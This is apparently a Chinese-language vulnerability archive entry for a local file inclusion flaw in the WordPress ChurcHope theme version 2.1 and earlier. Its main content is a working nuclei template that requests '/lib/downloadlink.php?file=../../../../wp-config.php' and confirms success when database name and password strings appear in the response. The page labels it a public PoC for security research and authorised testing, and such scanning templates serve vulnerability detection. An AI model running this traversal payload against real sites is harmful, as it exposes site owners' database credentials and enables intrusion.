---
title: 'churchope-lfi: WordPress ChurcHope Theme <= 2.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress ChurcHope Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/churchope-lfi.yaml
biupoc_url: https://poc.biu.life/ti/yre-ql95UnuRzDeQl8QCwZNnLKu3FrA6QgTxvoO1zS6kDrxzoP6nXDvzj_3tw-HxuMtOU8COPi8phzfkRrXx8y7DIgZWPx4wXFHfZ4ttJYiuvG_qW9zOIFeq
references:
- https://wpscan.com/vulnerability/3c5833bd-1fe0-4eba-97aa-7d3a0c8fda15/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/churchope/churchope-21-local-file-inclusion
- https://vulners.com/wpvulndb/WPVDB-ID:3C5833BD-1FE0-4EBA-97AA-7D3A0C8FDA15
- https://wpscan.com/theme/churchope/
- https://seguridadwp.es/vulnerabilidades-wp/2014/12/churchope-churchope-2-1-local-file-inclusion-a44d02b9
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/vulnerabilities/wordpress/churchope-lfi.yaml
- https://www.wordfence.com/blog/2016/08/top-20-attacked-themes-and-who/
---

# churchope-lfi: WordPress ChurcHope Theme <= 2.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yre-ql95UnuRzDeQl8QCwZNnLKu3FrA6QgTxvoO1zS6kDrxzoP6nXDvzj_3tw-HxuMtOU8COPi8phzfkRrXx8y7DIgZWPx4wXFHfZ4ttJYiuvG_qW9zOIFeq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress ChurcHope Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress ChurcHope Theme <= 2.1 is susceptible to local file inclusion. The vulnerability is caused by improper filtration of user-supplied input passed via the 'file' HTTP GET parameter to the '/lib/downloadlink.php' script, which is publicly accessible.

## PoC

```yaml
id: churchope-lfi

info:
  name: WordPress ChurcHope Theme <= 2.1 - Local File Inclusion
  author: dhiyaneshDK
  severity: high
  description: WordPress ChurcHope Theme <= 2.1 is susceptible to local file inclusion. The vulnerability is caused by improper filtration of user-supplied input passed via the 'file' HTTP GET parameter to the '/lib/downloadlink.php' script, which is publicly accessible.
  reference:
    - https://wpscan.com/vulnerability/3c5833bd-1fe0-4eba-97aa-7d3a0c8fda15
  classification:
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: wp,wpscan,wordpress,wp-theme,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/themes/churchope/lib/downloadlink.php?file=../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e047b834b91c1ab2da9ef7a00e67c4f02148ae1f4e9c8de6fcbb8fdd29944dac022100961aa54ec1e945e02ae36f0ea53dfb3e907f28e11b7d7a374168ef7bd5fd7d4f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_churchope-lfi-wordpress-churchope-theme-2-1-local-file-inclusion.yaml`](../../pocs/2025/2025_churchope-lfi-wordpress-churchope-theme-2-1-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/churchope-lfi.yaml
- https://wpscan.com/vulnerability/3c5833bd-1fe0-4eba-97aa-7d3a0c8fda15/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/churchope/churchope-21-local-file-inclusion
- https://vulners.com/wpvulndb/WPVDB-ID:3C5833BD-1FE0-4EBA-97AA-7D3A0C8FDA15
- https://wpscan.com/theme/churchope/
- https://seguridadwp.es/vulnerabilidades-wp/2014/12/churchope-churchope-2-1-local-file-inclusion-a44d02b9
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/vulnerabilities/wordpress/churchope-lfi.yaml
- https://www.wordfence.com/blog/2016/08/top-20-attacked-themes-and-who/
